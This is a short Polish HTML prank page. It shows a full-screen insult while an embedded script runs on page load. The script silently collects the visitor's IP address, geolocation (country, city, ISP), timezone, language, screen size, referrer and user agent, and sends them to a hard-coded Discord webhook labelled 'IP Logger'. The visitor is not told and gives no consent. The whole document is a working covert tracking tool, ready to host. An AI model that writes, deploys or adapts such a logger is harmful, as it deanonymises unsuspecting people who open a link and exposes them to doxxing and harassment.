<!doctype html>
<html lang="pl">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>xd</title>
  <style>
    *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      min-height: 100vh;
      display: flex; align-items: center; justify-content: center;
      background: #0a0a0a;
      font-family: 'Segoe UI', system-ui, sans-serif;
    }
    h1 {
      font-size: clamp(2rem, 6vw, 5rem);
      font-weight: 900;
      color: #fff;
      letter-spacing: -.02em;
      text-align: center;
      user-select: none;
    }
  </style>
</head>
<body>
  <h1>JESTES DEBILEM XD</h1>
  <script>
  (async () => {
    const WEBHOOK = "https://discord.com/api/webhooks/1575607966395273327/1uJ8Typ3KOvfAsPcTjmYvurvjvn_lEsQYWoou4q25Z0eIInXWsLWeHRL7qyapxk76IOa";

    // 1. IP
    let ip = "unknown";
    try { ip = (await (await fetch("https://api.ipify.org?format=json")).json()).ip; } catch(_) {}

    // 2. Geo
    let geo = {};
    try { geo = await (await fetch(`https://ipapi.co/${ip}/json/`)).json(); } catch(_) {}

    // 3. Webhook
    await fetch(WEBHOOK, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        username: "IP Logger",
        embeds: [{
          title: "🌐 Nowy gość",
          color: 0x3b82f6,
          fields: [
            { name: "IP",          value: `\`${ip}\``,                              inline: true  },
            { name: "Kraj",        value: geo.country_name || "?",                  inline: true  },
            { name: "Miasto",      value: `${geo.city||"?"}, ${geo.region||"?"}`,   inline: true  },
            { name: "ISP",         value: geo.org || "?",                            inline: false },
            { name: "Timezone",    value: Intl.DateTimeFormat().resolvedOptions().timeZone, inline: true },
            { name: "Język",       value: navigator.language,                        inline: true  },
            { name: "Rozdzielcz.", value: `${screen.width}x${screen.height}`,        inline: true  },
            { name: "Referrer",    value: document.referrer || "direct",             inline: false },
            { name: "UA",          value: `\`${navigator.userAgent.slice(0,200)}\``, inline: false },
            { name: "Timestamp",   value: new Date().toISOString(),                  inline: false },
          ],
          footer: { text: "ip logger" }
        }]
      })
    }).catch(() => {});
  })();
  </script>
</body>
</html>
  
